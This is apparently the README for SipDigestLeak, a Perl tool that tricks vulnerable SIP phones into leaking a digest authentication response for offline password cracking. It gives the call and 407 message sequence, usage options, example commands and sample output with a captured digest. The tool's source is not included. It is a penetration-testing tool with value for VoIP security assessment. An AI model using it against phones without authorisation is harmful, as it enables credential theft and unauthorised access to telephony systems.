SipDigestLeak exploits the vulnerability discovered by Sandro Gauci that affects a large number of hardware and software devices. The description of the vulnerability is here: https://resources.enablesecurity.com/resources/sipdigestleak-tut.pdf

The goal is to make a call to a telephone device (by a INVITE message). When in the other side someone answer the call, there will be no audio and then he or she will hang up. Then we will receive a BYE message. Next we will send a 407 proxy authentication required. If the telephone device is vulnerable, it will response with another BYE message that will include an authentication response.

Having the response we can try to obtain the password by a bruteforce attack on our local machine.

```
Script                                                         Phone
      ---> INVITE                                          ---> 
      <--- 100 Trying                                      <---
      <--- 180 Ringing                                     <---
      <--- 200 OK                                          <---
      ---> ACK                                             --->
      <--- BYE                                             <---
      ---> 407 Proxy Authentication Required (with digest) ---> 
      <--- BYE (with digest response)                      <---
```

# Usage #
```
$ perl sipdigestleak.pl

SipDigestLeak - by Pepelux <pepeluxx@gmail.com>
-------------

Usage: perl sipdigestleak.pl -h <host> [options]
 
== Options ==
-fu  <string>    = From User (by default 100)
-fn  <string>    = From Name
-tu  <string>    = To User (by default 100)
-tn  <string>    = To Name
-cd <string>     = Contact Domain (by default 1.1.1.1)
-d  <string>     = Domain (by default: destination IP address)
-l  <integer>    = Local port (default: 5070)
-r  <integer>    = Remote port (default: 5060)
-ua <string>     = Customize the UserAgent
-sd <filename>   = Save data in a format SIPDump file
-v               = Verbose (trace information)
-version         = Show version and search for updates
 
== Examples ==
$ perl sipdigestleak.pl -h 192.168.0.1
$ perl sipdigestleak.pl -h 192.168.0.1 -r 5080 -v
\$ perl $0 -h 192.168.0.1 -sd data.txt
\$ perl $0 -h 192.168.0.1 -fu 666666666 -fn Devil
```

# Example #
```
$ perl sipdigestleak.pl -h 192.168.1.127
[+] Connecting to 192.168.1.127
[+] Sending INVITE 100 => 100
[-] 100 Trying
[-] 180 Ringing
[-] 200 OK
[+] Sending ACK
[+] Waiting for the BYE message
[-] BYE received
[+] Sending 407 Proxy Authentication Required
[-] Auth: Digest username="testuser", realm="asterisk", nonce="treu3t1u", uri="sip:100@192.168.1.129:58134;transport=udp", response="c903022ba520f48292c24ddb376ba8a4", algorithm=MD5
```